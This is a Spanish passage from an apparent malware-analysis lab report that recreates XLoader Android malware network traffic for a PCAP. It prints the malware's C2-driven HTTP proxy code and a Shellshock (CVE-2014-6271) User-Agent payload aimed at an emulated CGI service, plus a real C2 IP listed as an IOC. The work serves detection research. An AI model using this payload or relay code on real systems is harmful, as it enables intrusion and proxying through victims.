4. Inicia la aplicación si existe el intento de lanzamiento.

### Relé HTTP, T1604 y T1428

Durante el arranque, XLoader registra `http` como un método que el C2 puede invocar. Al recibir esa orden, el teléfono actúa como intermediario: realiza una nueva solicitud HTTP hacia la URL indicada por el servidor y devuelve el resultado por el canal C2. Es decir, no es más que un Proxy exclusivamente HTTP. El manejador recibe cuatro parámetros, en este orden:

1. URL de destino como cadena.
2. Método HTTP como cadena.
3. Mapa de cabeceras; cada valor debe ser una matriz.
4. Cuerpo como `byte[]`.

El alta del manejador y su implementación enlazan directamente la orden C2 con una nueva conexión HTTP originada por el dispositivo:

```java
peer.register("http", httpHandler);

HttpURLConnection connection =
    (HttpURLConnection) new URL(url).openConnection();
connection.setUseCaches(false);
connection.setRequestMethod(method);
connection.setInstanceFollowRedirects(true);

for (Map.Entry entry : headers.entrySet()) {
    for (Object value : (Object[]) entry.getValue()) {
        connection.setRequestProperty(
            (String) entry.getKey(),
            String.valueOf(value)
        );
    }
}

if (body.length != 0) {
    connection.getOutputStream().write(body);
}

int status = connection.getResponseCode();
Map<String, List<String>> responseHeaders = connection.getHeaderFields();
InputStream input;
try {
    input = connection.getInputStream();
} catch (Throwable ignored) {
    input = connection.getErrorStream();
}
return new Object[]{ status, responseHeaders, readAll(input) };
```

Este código implementa un intermediario HTTP de petición y respuesta. La capacidad resulta suficiente para T1604 porque el servicio de destino recibe una conexión originada por el dispositivo infectado, no por el C2. También permite cubrir T1428 cuando la propia transacción reproduce una petición de explotación compatible con esos cuatro campos. 

#### Vulnerabilidad seleccionada para el laboratorio

La explotación elegida es [CVE-2014-6271](https://nvd.nist.gov/vuln/detail/CVE-2014-6271), conocida como Shellshock. Las versiones vulnerables de Bash procesan como una función determinadas cadenas recibidas mediante variables de entorno y ejecutan el texto añadido después de su definición. En un servicio CGI, Apache convierte cabeceras HTTP en variables de entorno antes de iniciar el programa; por ejemplo, `User-Agent` se expone como `HTTP_USER_AGENT`. NVD documenta `mod_cgi` y `mod_cgid` de Apache como vectores de explotación, y las [reglas de mitigación de Red Hat](https://access.redhat.com/articles/1212303) detectan en las cabeceras el comienzo de una definición de función de Bash.

La vulnerabilidad encaja con las restricciones de XLoader: solo requiere una petición HTTP a un CGI y una cabecera controlada. El [módulo `http-shellshock` de Nmap](https://github.com/nmap/nmap/blob/master/scripts/http-shellshock.nse) antepone una definición de función vacía al comando y permite insertar el vector completo en `User-Agent`; la petición elegida conserva esa misma estructura pública. 

Por tanto, la petición relacionada con la vulnerabilidad seleccionada para el laboratorio utilizará `GET http://vuln.lab/cgi-bin/status`, un cuerpo vacío y el siguiente valor de `User-Agent`:

```text
() { :;}; echo; /usr/bin/id
```

La parte `() { :;}` tiene la forma de una definición de función aceptada por las versiones vulnerables de Bash. El texto situado después de `};` contiene el comando que se ejecutaría al importar la variable; `echo` separa la salida CGI y `/usr/bin/id` produce un resultado breve y reconocible.

La orden del C2 tendrá esta forma lógica después de desempaquetar MessagePack:

```text
map {
  "jsonrpc": "2.0",
  "method": "http",
  "id": hp,
  "params": array [
    "http://vuln.lab/cgi-bin/status",
    "GET",
    map {
      "User-Agent": array ["() { :;}; echo; /usr/bin/id"]
    },
    bin("")
  ]
}
```

El dispositivo ejecuta `new URL(url).openConnection()`, exige que sea `HttpURLConnection`, desactiva la caché, establece el método recibido y activa las redirecciones. Recorre cada matriz de valores y llama repetidamente a `setRequestProperty`; esta función reemplaza el valor anterior, por lo que para una cabecera con varios elementos solo queda efectivo el último. Si el cuerpo tiene longitud distinta de cero, lo escribe en `getOutputStream()`; esa llamada puede activar de forma implícita el modo de salida y cabeceras propias de la plataforma. No se configuran tiempos de conexión ni lectura, de modo que durante la captura el servicio emulado deberá responder sin demora.

Después obtiene el código, `getHeaderFields()` y el flujo de entrada. Si falla el flujo normal, usa `getErrorStream()`. Lee el cuerpo entero y responde al C2, con el mismo `id`, con una matriz `result` con el contenido:

`[código_entero, mapa_de_cabeceras, cuerpo_byte_array]`

La solicitud generada por el teléfono constituye una segunda conversación de red. En el laboratorio, `HttpURLConnection` añade `Host`, mantiene la conexión como `Keep-Alive` y anuncia soporte para `gzip`. La petición tendrá esta forma:

```http
GET /cgi-bin/status HTTP/1.1
User-Agent: () { :;}; echo; /usr/bin/id
Host: vuln.lab
Connection: Keep-Alive
Accept-Encoding: gzip
```

El servicio comprueba la ruta y la cabecera exactas. Cuando ambas coinciden, devuelve una respuesta determinista con una firma de servidor coherente con el CGI representado. La fecha cambia en cada ejecución; no se añade ninguna cabecera que identifique el laboratorio ni la vulnerabilidad:

```http
HTTP/1.1 200 OK
Server: Apache/2.4.7 (Ubuntu)
Date: <fecha HTTP>
Content-Type: text/plain; charset=us-ascii
Content-Length: 44
Connection: close

uid=1000(cgi) gid=1000(cgi) groups=1000(cgi)
```

El dispositivo encapsula el resultado completo y lo devuelve por el primer canal:

```text
map {"jsonrpc": "2.0", "id": hp,
     "result": array [200, map {<cabeceras de respuesta>},
                       bin("uid=1000(cgi) gid=1000(cgi) groups=1000(cgi)")]}
```

El mapa de respuesta puede contener una clave nula para la línea de estado, comportamiento propio de `HttpURLConnection`. 

La misma secuencia proporciona dos evidencias diferenciadas. [T1604, Proxy Through Victim](https://attack.mitre.org/techniques/T1604/) queda reflejada porque el C2 utiliza el dispositivo para alcanzar `vuln.lab` y recibe la respuesta a través del canal C2. [T1428, Exploitation of Remote Services](https://attack.mitre.org/techniques/T1428/) queda reflejada por la cabecera fiel a CVE-2014-6271 y por la respuesta controlada que confirma que el servicio emulado reconoció la explotación.

### Secuencia comunicativa

La secuencia muestra los intercambios de red necesarios para las cinco técnicas seleccionadas. El orden relativo de las dos consultas a Twitter y de la apertura del C2 puede variar durante la ejecución; el diagrama adopta un orden nominal para facilitar la lectura. 

```mermaid
sequenceDiagram
    participant APP as Aplicación XLoader
    participant DNS as Servicio DNS
    participant TW as Twitter emulado
    participant WEB as Servidor del WebView
    participant C2 as Servidor C2
    participant VULN as Servicio CGI vulnerable

    APP->>DNS: Consulta A o AAAA de twitter.com
    DNS-->>APP: Dirección controlada
    APP->>TW: HTTPS GET sdfghuio342
    TW-->>APP: HTTP 200 con título CJK del C2
    Note over APP,TW: Extrae el título y decodifica host y puerto

    APP->>C2: Conexión TCP al puerto 28833
    Note over APP,C2: TLS solo si la dirección deriva de ssl
    Note over APP,C2: No hay GET Upgrade ni respuesta 101
    APP->>C2: Tramas binarias enmascaradas state y ondbm
    C2-->>APP: Respuestas con los mismos identificadores
    APP->>C2: Trama binaria enmascarada con hello
    C2-->>APP: Trama binaria con result nil
    APP->>C2: Nueva llamada state y consultas iniciales
    C2-->>APP: Respuestas con los mismos identificadores

    APP->>TW: HTTPS GET fdgoer343
    TW-->>APP: HTTP 200 con título CJK de la URL del WebView
    WV->>DNS: Consulta A o AAAA de webview.lab
    DNS-->>WV: Dirección controlada
    WV->>WEB: HTTP GET de la página
    WEB-->>WV: HTTP 200 con contenido controlado

    APP->>C2: getPkgMap con false
    C2-->>APP: Mapa de paquetes dentro de binario MessagePack
    APP->>C2: getPkgData para la APK adicional
    C2-->>APP: APK completa dentro de binario MessagePack

    C2->>APP: Orden RPC http con vector Shellshock
    APP->>DNS: Consulta A o AAAA de vuln.lab
    DNS-->>APP: Dirección controlada
    APP->>VULN: HTTP GET al CGI con User Agent malicioso
    Note over APP,VULN: CVE 2014 6271 con comando id
    VULN-->>APP: HTTP 200 con resultado controlado de id
    APP-->>C2: Resultado RPC con código cabeceras y cuerpo
```

### Laboratorio de generación del PCAP

El laboratorio ejecuta la muestra original en una máquina virtual Android 22 AOSP, configurada previamente con la región coreana. Las entidades se han establecido tal que así:

| Entidad                             | Dirección y servicio | Procedencia                                                                                                                                                                                                                                    |
| ----------------------------------- | -------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| DNS controlado                      | `10.230.31.53:53`    | Dirección privada asignada al resolutor del laboratorio.                                                                                                                                                                                       |
| Twitter emulado                     | `10.230.31.11:443`   | Dirección privada elegida para entregar las cadenas codificadas con el C2 y la URL del `WebView`. Representa un servicio legítimo abusado y no es un IOC.                                                                                      |
| C2 de XLoader                       | `1.162.98.240:28833` | IOC incluido por Trend Micro entre los servidores de XLoader en su [informe técnico sobre XLoader y FakeSpy](https://documents.trendmicro.com/assets/pdf/wp-evolution-of-xloader-and-fakespy-two-interconnected-android-malware-families.pdf). |
| Servidor de contenido del `WebView` | `10.230.31.20:80`    | La URL será `http://webview.lab/` de manera controlada. No se han encontrado IOCs para esta entidad de red.                                                                                                                                    |
| CGI vulnerable emulado              | `10.230.31.30:80`    | Con URL `http://vuln.lab/cgi-bin/status`                                                                                                                                                                                                       |


